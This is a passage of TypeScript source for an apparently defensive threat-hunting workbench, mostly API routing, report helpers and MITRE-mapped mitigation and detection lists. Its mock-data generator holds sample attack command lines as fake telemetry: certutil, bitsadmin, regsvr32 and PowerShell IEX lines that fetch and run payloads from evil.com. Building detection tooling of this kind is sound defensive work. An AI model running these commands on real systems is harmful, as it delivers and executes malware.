        let filteredTemplates = [...templates];
        
        if (category) {
          filteredTemplates = filteredTemplates.filter(t => t.category === category);
        }
        if (difficulty) {
          filteredTemplates = filteredTemplates.filter(t => t.difficulty === difficulty);
        }

        return jsonResponse({
          templates: filteredTemplates,
          total: filteredTemplates.length,
          categories: [...new Set(templates.map(t => t.category))],
          difficulties: ['beginner', 'intermediate', 'advanced', 'expert']
        }, 200, corsHeaders);
      }

      // Default 404
      return errorResponse('Endpoint not found', 404);

    } catch (error) {
      console.error('Error processing request:', error);
      return errorResponse('Internal server error', 500);
    }
  }
});

console.log(`
╔═══════════════════════════════════════════════════════════════╗
║                                                               ║
║   🎯 THREAT HUNTING WORKBENCH                                ║
║   ─────────────────────────────────────                       ║
║   Proactive Threat Hunting & Hypothesis-Driven Investigation ║
║                                                               ║
║   📍 Server running at: http://localhost:${PORT}               ║
║   🔍 Endpoints: ${Object.keys(server).length}+ API routes                          ║
║   📊 Data Sources: ${dataSources.filter(d => d.status === 'connected').length} connected                        ║
║   🎯 Active Hunts: ${hunts.filter(h => h.status === 'active').length}                                   ║
║                                                               ║
╚═══════════════════════════════════════════════════════════════╝
`);

// ===== HELPER FUNCTIONS FOR MOCK DATA GENERATION =====

function generateMockQueryResults(query: string): Record<string, unknown>[] {
  const numResults = Math.floor(Math.random() * 20) + 5;
  const results: Record<string, unknown>[] = [];
  
  for (let i = 0; i < numResults; i++) {
    results.push({
      _id: `result-${i}`,
      timestamp: new Date(Date.now() - Math.floor(Math.random() * 86400000 * 7)).toISOString(),
      hostname: `WS-${String(Math.floor(Math.random() * 200)).padStart(4, '0')}`,
      username: [`admin`, `jsmith`, `jdoe`, `svc_account`, `backup_admin`][Math.floor(Math.random() * 5)],
      processName: [`powershell.exe`, `cmd.exe`, `wscript.exe`, `certutil.exe`, `bitsadmin.exe`][Math.floor(Math.random() * 5)],
      commandLine: generateMockCommandLine(),
      eventId: [1, 10, 4688, 4656, 4104][Math.floor(Math.random() * 5)],
      severity: ['info', 'low', 'medium', 'high', 'critical'][Math.floor(Math.random() * 5)],
      score: Math.floor(Math.random() * 100)
    });
  }
  
  return results;
}

function generateMockCommandLine(): string {
  const templates = [
    'powershell.exe -NoP -NonI -W Hidden -Enc JABjAD0gIgB...',
    'cmd.exe /c "whoami /all > %TEMP%\\out.txt"',
    'certutil -urlcache -split -f http://evil.com/payload.dll %TEMP%\\update.dll',
    'bitsadmin /transfer job /download /priority high http://evil.com/file.exe C:\\Users\\admin\\file.exe',
    'powershell -c "(New-Object Net.WebClient).DownloadString(\'http://evil.com/script.ps1\') | IEX"',
    'wscript.exe //nologo //B C:\\Users\\admin\\AppData\\Local\\Temp\\payload.vbs',
    'regsvr32.exe /s /u /i:http://evil.com payload.sct scrobj.dll',
    'rundll32.exe javascript:"\\..\\mshtml,RunHTMLApplication ..."'
  ];
  return templates[Math.floor(Math.random() * templates.length)];
}

function getMitigationStrategies(techniqueId: string): string[] {
  const strategies: Record<string, string[]> = {
    'T1059.001': [
      'Implement Application Control to prevent unauthorized PowerShell execution',
      'Enable Constrained Language Mode for PowerShell',
      'Deploy AMSI (Antimalware Scan Interface) integration',
      'Monitor and block encoded command arguments'
    ],
    'T1003.001': [
      'Enable Windows Defender Credential Guard',
      'Implement PPL (Protected Process Light) for LSASS',
      'Monitor for LSASS handle access with Sysmon Event ID 10',
      'Restrict administrative privileges'
    ],
    'T1021.002': [
      'Segment networks to limit lateral movement paths',
      'Implement LAPS for unique local administrator passwords',
      'Monitor and alert on unusual SMB connections',
      'Disable SMBv1 and consider blocking admin shares'
    ]
  };
  return strategies[techniqueId] || ['Implement defense-in-depth strategy', 'Enable comprehensive logging', 'Deploy EDR solution'];
}

function getDetectionOpportunities(techniqueId: string): string[] {
  const opportunities: Record<string, string[]> = {
    'T1059.001': [
      'PowerShell Script Block Logging (Event ID 4104)',
      'Process creation with encoded commands',
      'Network connections from powershell.exe',
      'Module loads for .NET assemblies'
    ],
    'T1003.001': [
      'Sysmon Event ID 10 (Process Access)',
      'Event ID 4656 (Handle to an object requested)',
      'EDR alerts for LSASS access',
      'Memory scan for known dump tools'
    ]
  };
  return opportunities[techniqueId] || ['Enable comprehensive audit logging', 'Deploy behavioral EDR rules'];
}

function calculateDuration(start: string, end: string): string {
  const diff = new Date(end).getTime() - new Date(start).getTime();
  const hours = Math.floor(diff / 3600000);
  const minutes = Math.floor((diff % 3600000) / 60000);
  return `${hours}h ${minutes}m`;
}

function generateExecutiveSummary(hunt: Hunt, huntFindings: Finding[], huntIndicators: Indicator[]): string {
  const criticalCount = huntFindings.filter(f => f.severity === 'critical').length;
  const confirmedIOCs = huntIndicators.filter(i => i.status === 'confirmed').length;
  
  return `Hunt "${hunt.name}" (${hunt.status}) identified ${huntFindings.length} findings including ${criticalCount} critical issues. ${confirmedIOCs} IOCs were confirmed and should be blocked immediately. The investigation revealed evidence of ${hunt.tags.slice(0, 3).join(', ')} activity requiring immediate attention.`;
}

function groupBy<T>(array: T[], key: keyof T): Record<string, number> {
  return array.reduce((acc, item) => {
    const val = String(item[key]);
    acc[val] = (acc[val] || 0) + 1;
    return acc;
  }, {} as Record<string, number>);
}

function generateTimeline(hunt: Hunt, huntFindings: Finding[], huntNotes: Note[]): object[] {
  const timeline = [
    { timestamp: hunt.createdAt, event: 'Hunt started', type: 'milestone' },
    ...huntFindings.map(f => ({ timestamp: f.createdAt, event: `Finding: ${f.title}`, type: 'finding', severity: f.severity })),
    ...huntNotes.map(n => ({ timestamp: n.createdAt, event: `Note by ${n.author}`, type: 'note' }))
  ];
  
  if (hunt.completedAt) {
    timeline.push({ timestamp: hunt.completedAt, event: 'Hunt completed', type: 'milestone' });
  }
  
  return timeline.sort((a, b) => new Date(a.timestamp).getTime() - new Date(b.timestamp).getTime());
}

function generateRecommendations(hunt: Hunt, huntFindings: Finding[]): string[] {
  const recommendations: string[] = [];
  
  if (huntFindings.some(f => f.severity === 'critical')) {
    recommendations.push('Immediately isolate affected systems and initiate incident response procedures');
  }
  
  if (huntFindings.some(f => f.category === 'Persistence')) {
    recommendations.push('Review and harden persistence mechanisms across the environment');
  }
  
  recommendations.push('Update detection rules based on newly discovered indicators');
  recommendations.push('Conduct threat hunting follow-up on related attack vectors');
  recommendations.push('Document lessons learned and add to knowledge base');
  
  return recommendations;
}

function generateNextSteps(status: string): string[] {
  switch (status) {
    case 'active':
      return ['Continue executing hunt queries', 'Analyze pending findings', 'Correlate with threat intelligence'];
    case 'completed':
      return ['Generate final report', 'Archive artifacts and evidence', 'Schedule follow-up hunt'];
    case 'paused':
      return ['Review hunt progress', 'Assess resource requirements', 'Decide whether to resume or close'];
    default:
      return ['Define hunt scope', 'Select appropriate queries', 'Assign hunters'];
  }
}

function getTopTactics(): object[] {
  return [
    { tactic: 'Execution', count: 28, percentage: 35 },
    { tactic: 'Credential Access', count: 18, percentage: 22 },
    { tactic: 'Lateral Movement', count: 15, percentage: 19 },
    { tactic: 'Persistence', count: 12, percentage: 15 },
    { tactic: 'Command and Control', count: 7, percentage: 9 }
  ];
}

function getDataSourceCoverage(): object[] {
  return dataSources.map(ds => ({
    name: ds.name,
    status: ds.status,
    records: ds.recordCount,
    lastSync: ds.lastSync,
    coverage: Math.min(100, Math.round(ds.recordCount / 100000))
  }));
}

function getHunterActivity(): object[] {
  return [
    { hunter: 'hunter-1', huntsActive: 2, findingsCreated: 8, queriesExecuted: 45, lastActivity: '2 hours ago' },
    { hunter: 'hunter-2', huntsActive: 2, findingsCreated: 5, queriesExecuted: 38, lastActivity: '1 hour ago' },
    { hunter: 'hunter-3', huntsActive: 0, findingsCreated: 3, queriesExecuted: 22, lastActivity: '3 days ago' }
  ];
}

function generateTrendData(period: string): object[] {
  const days = period === '7d' ? 7 : period === '30d' ? 30 : 90;
  const trend = [];
  
  for (let i = days; i >= 0; i--) {
    const date = new Date();
    date.setDate(date.getDate() - i);
    trend.push({
      date: date.toISOString().split('T')[0],
      huntsStarted: Math.floor(Math.random() * 3),
      huntsCompleted: Math.floor(Math.random() * 2),
      findingsCreated: Math.floor(Math.random() * 5),
      indicatorsAdded: Math.floor(Math.random() * 4)
    });
  }
  
  return trend;
}

function getTechniqueCoverage(): object[] {
  return [
    { technique: 'T1059.001 (PowerShell)', covered: true, detectionQuality: 'high', queries: 5 },
    { technique: 'T1003.001 (LSASS)', covered: true, detectionQuality: 'high', queries: 4 },
    { technique: 'T1021.002 (SMB)', covered: true, detectionQuality: 'medium', queries: 3 },
    { technique: 'T1071.001 (HTTP C2)', covered: true, detectionQuality: 'medium', queries: 3 },
    { technique: 'T1547.001 (Run Keys)', covered: true, detectionQuality: 'high', queries: 4 },
    { technique: 'T1048.003 (DNS Exfil)', covered: false, detectionQuality: null, queries: 0 },
    { technique: 'T1218.010 (Regsvr32)', covered: true, detectionQuality: 'low', queries: 2 },
    { technique: 'T1562.001 (Defenses)', covered: true, detectionQuality: 'medium', queries: 3 }
  ];
}

function extractMentions(content: string): string[] {
  const mentionRegex = /@(\w+)/g;
  const mentions: string[] = [];
  let match;
  while ((match = mentionRegex.exec(content)) !== null) {
    mentions.push(match[1]);
  }
  return [...new Set(mentions)];
}

export { server };
